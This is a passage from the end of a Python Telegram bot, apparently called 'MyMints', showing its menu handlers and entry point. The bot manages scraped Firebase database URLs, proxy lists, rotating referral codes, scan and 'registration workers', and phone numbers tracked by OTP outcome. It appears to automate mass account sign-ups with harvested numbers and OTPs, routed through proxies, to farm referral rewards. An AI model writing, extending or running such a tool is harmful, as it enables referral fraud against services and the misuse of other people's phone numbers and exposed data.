            bot.answer_callback_query(call.id)

        elif d == "fb_view":
            urls = U(uid)["firebases"]
            if not urls:
                txt = "🔥 Your Firebase list is empty."
            else:
                lines = [f"{i}. <code>{html.escape(u)}</code>" for i, u in enumerate(urls[:30], 1)]
                txt = "<b>🔥 YOUR FIREBASES (first 30)</b>\n" + "\n".join(lines)
                if len(urls) > 30:
                    txt += f"\n...and {len(urls) - 30} more"
            mk = types.InlineKeyboardMarkup().add(_b("🔙 Back", "nav_fb"))
            _edit(call, txt, mk)
            bot.answer_callback_query(call.id)

        elif d == "fb_del":
            user_input_state[uid] = "del_fb_index"
            mk = types.InlineKeyboardMarkup().add(_b("❌ Cancel", "nav_fb"))
            _edit(call, f"🔢 Send the index to delete (1-{len(U(uid)['firebases'])}):", mk)
            bot.answer_callback_query(call.id)

        elif d == "fb_clear":
            mk = types.InlineKeyboardMarkup(row_width=2)
            mk.add(_b("⚠️ YES, clear", "fb_clear_yes"), _b("❌ No", "nav_fb"))
            _edit(call, f"⚠️ Delete ALL {len(U(uid)['firebases'])} of your Firebases?", mk)
            bot.answer_callback_query(call.id)

        elif d == "fb_clear_yes":
            with storage_lock:
                U(uid)["firebases"] = []
                U(uid)["last_index"] = 0
            save()
            bot.answer_callback_query(call.id, "Cleared", show_alert=True)
            _edit(call, "🧹 Your Firebase list is cleared.", kb_main(uid))

        elif d == "fb_check":
            bot.answer_callback_query(call.id, "Checking in background...")

            def _check():
                urls = list(U(uid)["firebases"])
                lines = []
                for u in urls:
                    alive = _fb(f"{u}/.json?shallow=true") is not None
                    lines.append(f"{'✅' if alive else '❌'} <code>{html.escape(u)}</code>")
                txt = "<b>🏥 Firebase check</b>\n" + ("\n".join(lines) if lines else "No Firebases saved.")
                bot.send_message(chat, txt[:4000], reply_markup=kb_main(uid))

            threading.Thread(target=_check, daemon=True).start()

        elif d == "nav_proxy":
            user_input_state.pop(uid, None)
            r = U(uid)
            txt = f"<b>🌐 PROXY MANAGE</b>\nYour proxies: <b>{len(r['proxies'])}</b>\n\nChoose an action:"
            mk = types.InlineKeyboardMarkup(row_width=2)
            mk.row(_b("➕ Add Proxy", "proxy_add"), _b("📁 Upload .txt", "proxy_upload"))
            mk.row(_b("👁️ View Proxies", "proxy_view"), _b("🗑️ Remove One", "proxy_del"))
            mk.row(_b("🧹 Clear All", "proxy_clear"), _b("⚡ Test Proxies", "proxy_test"))
            mk.row(_b("🔙 Back to Menu", "nav_dash"))
            _edit(call, txt, mk)
            bot.answer_callback_query(call.id)

        elif d == "proxy_add":
            user_input_state[uid] = {"kind": "proxy_collect", "buf": []}
            mk = types.InlineKeyboardMarkup().add(_b("❌ Cancel", "nav_proxy"))
            _edit(call, "✍️ Send proxies, one per line (any format, auto-detected). Multiple messages OK. Type <b>DONE</b> to save, or /cancel.", mk)
            bot.answer_callback_query(call.id)

        elif d == "proxy_upload":
            user_input_state[uid] = "upload_proxy_txt"
            mk = types.InlineKeyboardMarkup().add(_b("❌ Cancel", "nav_proxy"))
            _edit(call, "📁 Upload your proxy <b>.txt</b> now, or paste the text. /cancel to stop.", mk)
            bot.answer_callback_query(call.id)

        elif d == "proxy_view":
            px = U(uid)["proxies"]
            if not px:
                txt = "🌐 You have no proxies yet."
            else:
                lines = [f"{i}. <code>{html.escape(_mask(p))}</code>" for i, p in enumerate(px[:30], 1)]
                txt = "<b>🌐 YOUR PROXIES (first 30)</b>\n" + "\n".join(lines)
            mk = types.InlineKeyboardMarkup().add(_b("🔙 Back", "nav_proxy"))
            _edit(call, txt, mk)
            bot.answer_callback_query(call.id)

        elif d == "proxy_del":
            user_input_state[uid] = "del_proxy_index"
            mk = types.InlineKeyboardMarkup().add(_b("❌ Cancel", "nav_proxy"))
            _edit(call, f"🔢 Send the index to delete (1-{len(U(uid)['proxies'])}):", mk)
            bot.answer_callback_query(call.id)

        elif d == "proxy_clear":
            mk = types.InlineKeyboardMarkup(row_width=2)
            mk.add(_b("⚠️ YES, clear", "proxy_clear_yes"), _b("❌ No", "nav_proxy"))
            _edit(call, f"⚠️ Delete ALL {len(U(uid)['proxies'])} of your proxies?", mk)
            bot.answer_callback_query(call.id)

        elif d == "proxy_clear_yes":
            with storage_lock:
                U(uid)["proxies"] = []
            save()
            bot.answer_callback_query(call.id, "Cleared", show_alert=True)
            _edit(call, "🧹 Your proxies are cleared.", kb_main(uid))

        elif d == "proxy_test":
            bot.answer_callback_query(call.id, "Testing...")

            def _test():
                px = list(U(uid)["proxies"])
                if not px:
                    bot.send_message(chat, "🌐 No proxies to test. Add one first.")
                    return
                lines, ok_n = [], 0
                for raw in px:
                    ok, detail = test_one_proxy(raw)
                    ok_n += ok
                    lines.append(f"{'✅' if ok else '❌'} <code>{html.escape(_mask(raw))}</code> {html.escape(detail)}")
                txt = (f"<b>⚡ Proxy test</b>\n✅ {ok_n} working | ❌ {len(px) - ok_n} failed\n"
                       + "\n".join(lines))
                bot.send_message(chat, txt[:4000], reply_markup=kb_main(uid))

            threading.Thread(target=_test, daemon=True).start()

        elif d == "nav_ref":
            user_input_state.pop(uid, None)
            _ref_menu(call, uid)

        elif d == "ref_add":
            user_input_state[uid] = "add_ref_text"
            mk = types.InlineKeyboardMarkup().add(_b("❌ Cancel", "nav_ref"))
            _edit(call, "✍️ Send referral code(s). Multiple: space / comma / new line. /cancel to stop.", mk)
            bot.answer_callback_query(call.id)

        elif d == "ref_del":
            codes = U(uid)["referral_codes"]
            if not codes:
                bot.answer_callback_query(call.id, "No code yet.", show_alert=True)
                return
            user_input_state[uid] = "del_ref_index"
            mk = types.InlineKeyboardMarkup().add(_b("❌ Cancel", "nav_ref"))
            _edit(call, f"🔢 Send the index to remove (1-{len(codes)}):", mk)
            bot.answer_callback_query(call.id)

        elif d == "ref_clear":
            mk = types.InlineKeyboardMarkup(row_width=2)
            mk.add(_b("⚠️ YES, clear", "ref_clear_yes"), _b("❌ No", "nav_ref"))
            _edit(call, "⚠️ Clear all your referral codes?", mk)
            bot.answer_callback_query(call.id)

        elif d == "ref_clear_yes":
            with storage_lock:
                U(uid)["referral_codes"] = []
                U(uid)["ref_idx"] = 0
            save()
            bot.answer_callback_query(call.id, "Cleared")
            _ref_menu(call, uid)

        elif d == "nav_used":
            user_input_state.pop(uid, None)
            _used_menu(call, uid)

        elif d == "used_export":
            buf = io.BytesIO(export_permanent_txt(uid))
            buf.name = "my_permanent_numbers.txt"
            bot.answer_callback_query(call.id, "Exporting...")
            bot.send_document(chat, buf, caption="📤 Permanent numbers (success / old / already / limit)")

        elif d == "used_import":
            user_input_state[uid] = "import_numbers"
            mk = types.InlineKeyboardMarkup().add(_b("❌ Cancel", "nav_used"))
            _edit(call, "📥 <b>Import</b>: TXT file upload karo ya text paste karo.\n"
                        "Format: ek line mein ek number (optional <code>,status</code>).", mk)
            bot.answer_callback_query(call.id)

        elif d == "used_reset":
            mk = types.InlineKeyboardMarkup(row_width=2)
            mk.add(_b("⚠️ YES, reset failed", "used_reset_yes"), _b("❌ No", "nav_used"))
            _edit(call, "🔁 Failed numbers (otp_send_fail, otp_timeout, fail, verify_fail) reset karne hain?\n"
                        "Permanent numbers safe rahenge.", mk)
            bot.answer_callback_query(call.id)

        elif d == "used_reset_yes":
            n = reset_temp_numbers(uid)
            bot.answer_callback_query(call.id, f"Reset {n} failed numbers", show_alert=True)
            _used_menu(call, uid)

        elif d == "nav_workers" or d.startswith("wk_") or d.startswith("skip_"):
            if d.startswith("wk_in_"):
                kind = d.split("_")[2]                       # scan | reg
                user_input_state[uid] = f"wk_in_{kind}"
                mk = types.InlineKeyboardMarkup().add(_b("❌ Cancel", "nav_workers"))
                _edit(call, f"✍️ {kind} workers ka number type karo "
                            f"(1-{MAX_SCAN_WORKERS if kind == 'scan' else MAX_REG_WORKERS}):", mk)
                bot.answer_callback_query(call.id)
                return
            if d == "skip_in":
                user_input_state[uid] = "skip_in"
                mk = types.InlineKeyboardMarkup().add(_b("❌ Cancel", "nav_workers"))
                _edit(call, "✍️ Online skip limit type karo (jaise 150). Is se zyada online devices wala "
                            "Firebase skip hoga.", mk)
                bot.answer_callback_query(call.id)
                return
            if d == "skip_inc":
                set_online_skip_limit(uid, online_skip_limit(uid) + 10)
            elif d == "skip_dec":
                set_online_skip_limit(uid, online_skip_limit(uid) - 10)
            elif d.startswith("wk_"):
                _, kind, delta = d.split("_")
                key = "scan_workers" if kind == "scan" else "registration_workers"
                set_worker(uid, kind, U(uid)["workers"][key] + int(delta))
            bot.answer_callback_query(call.id)
            _workers_menu(call, uid)

        elif d == "fb_extract":
            ok, msg = extract_only(uid, chat)
            bot.answer_callback_query(call.id, msg, show_alert=not ok)

        elif d == "noop":
            bot.answer_callback_query(call.id)

        elif d == "nav_manual":
            user_input_state[uid] = {"kind": "manual_phone"}
            mk = types.InlineKeyboardMarkup().add(_b("❌ Cancel", "nav_dash"))
            _edit(call, "📲 <b>Manual Registration</b>\nSend the mobile number (10 digits):", mk)
            bot.answer_callback_query(call.id)

        elif d == "doc_as_fb":
            user_input_state[uid] = "upload_fb_txt"
            bot.answer_callback_query(call.id)
            bot.send_message(chat, "📁 Send the .txt file again to import as Firebase.")

        elif d == "doc_as_proxy":
            user_input_state[uid] = "upload_proxy_txt"
            bot.answer_callback_query(call.id)
            bot.send_message(chat, "📁 Send the .txt file again to import as proxies.")

        elif d == "reset_ask":
            mk = types.InlineKeyboardMarkup(row_width=2)
            mk.add(_b("⚠️ YES, reset my setup", "reset_yes"), _b("❌ No", "nav_dash"))
            _edit(call, "♻️ This clears YOUR proxies, referral codes, Firebases, stats and scan state.\n"
                        "Your used-number records are permanent and are NOT deleted. Continue?", mk)
            bot.answer_callback_query(call.id)

        elif d == "reset_yes":
            full_reset(uid)
            bot.answer_callback_query(call.id, "Reset done")
            prompt_setup(chat, uid)

    def _ref_menu(call, uid):
        codes = U(uid)["referral_codes"]
        lines = [f"{i}. <code>{html.escape(c)}</code>" for i, c in enumerate(codes, 1)]
        txt = (f"<b>🎯 REFERRAL CODES ({len(codes)})</b>\n"
               "Each new account gets the next code (rotation).\n\n"
               + ("\n".join(lines) if lines else "<i>No code yet</i>"))
        mk = types.InlineKeyboardMarkup(row_width=2)
        mk.row(_b("➕ Add Code(s)", "ref_add"), _b("🗑️ Remove One", "ref_del"))
        mk.row(_b("🧹 Clear All", "ref_clear"))
        mk.row(_b("🔙 Back to Menu", "nav_dash"))
        _edit(call, txt, mk)

    def _workers_menu(call, uid):
        w = U(uid)["workers"]
        skip = online_skip_limit(uid)
        txt = ("<b>👥 WORKER SETTINGS</b> (live apply)\n"
               f"🔥 Scan workers: <b>{w['scan_workers']}</b> (max {MAX_SCAN_WORKERS})\n"
               f"📝 Registration workers: <b>{w['registration_workers']}</b> (max {MAX_REG_WORKERS})\n"
               f"🚫 Online skip limit: <b>{skip}</b> (is se zyada online devices wala Firebase skip)")
        mk = types.InlineKeyboardMarkup()
        mk.row(_b("➖ Scan", "wk_scan_-1"), _b(str(w["scan_workers"]), "noop"), _b("➕ Scan", "wk_scan_+1"))
        mk.row(_b("✏️ Type scan number", "wk_in_scan"))
        mk.row(_b("➖ Reg", "wk_reg_-1"), _b(str(w["registration_workers"]), "noop"), _b("➕ Reg", "wk_reg_+1"))
        mk.row(_b("✏️ Type reg number", "wk_in_reg"))
        mk.row(_b("➖ 10", "skip_dec"), _b(str(skip), "noop"), _b("➕ 10", "skip_inc"))
        mk.row(_b("✏️ Type online skip number", "skip_in"))
        mk.row(_b("🔙 Back to Menu", "nav_dash"))
        _edit(call, txt, mk)

    def _used_menu(call, uid):
        with storage_lock:
            owned = [v for v in used_db.values() if v.get("owner") == str(uid)]
        counts = {}
        for v in owned:
            st2 = v.get("status", "?")
            counts[st2] = counts.get(st2, 0) + 1
        perm = sum(c for s2, c in counts.items() if s2 in PERMANENT_STATUSES)
        temp = sum(c for s2, c in counts.items() if s2 in TEMP_STATUSES)
        txt = (f"<b>📱 MY NUMBERS</b>\nTotal: <b>{len(owned)}</b> | Permanent: {perm} | Failed: {temp}\n\n"
               + "".join(f"• <code>{s2}</code>: {c}\n" for s2, c in sorted(counts.items()))
               + "\n<i>Permanent (success / old / already / limit) kabhi delete nahi hote. "
                 "Failed ko reset karke dubara try kar sakte ho.</i>")
        mk = types.InlineKeyboardMarkup(row_width=2)
        mk.row(_b("📤 Export (TXT)", "used_export"), _b("📥 Import (TXT)", "used_import"))
        mk.row(_b("🔁 Reset Failed", "used_reset"))
        mk.row(_b("🔙 Back", "nav_dash"))
        _edit(call, txt, mk)

    def run_polling():
        print(f"[TELEGRAM] bot started. Admin IDs: {ADMIN_IDS}")
        while True:
            try:
                bot.infinity_polling(timeout=20, long_polling_timeout=20)
            except Exception as e:
                print(f"[TELEGRAM] polling error: {e}")
                time.sleep(3)

    threading.Thread(target=run_polling, daemon=True).start()
    return bot


# ─────────────────────────────────────────────────────────────
# 10. ENTRYPOINT
# ─────────────────────────────────────────────────────────────
def main():
    print("MyMints bot starting...")
    load()
    bot_obj = setup_telegram_bot()
    if bot_obj is None:
        print("[FATAL] Telegram bot could not start. Check BOT_TOKEN and pyTelegramBotAPI.")
        sys.exit(1)

    def _shutdown(sig, frame):
        with ctx_lock:
            for c in ctxs.values():
                c.stop.set()
        save()
        sys.exit(0)

    signal.signal(signal.SIGTERM, _shutdown)
    signal.signal(signal.SIGINT, _shutdown)
    print("[READY] bot is running")
    while True:
        time.sleep(3600)


if __name__ == "__main__":
    main()
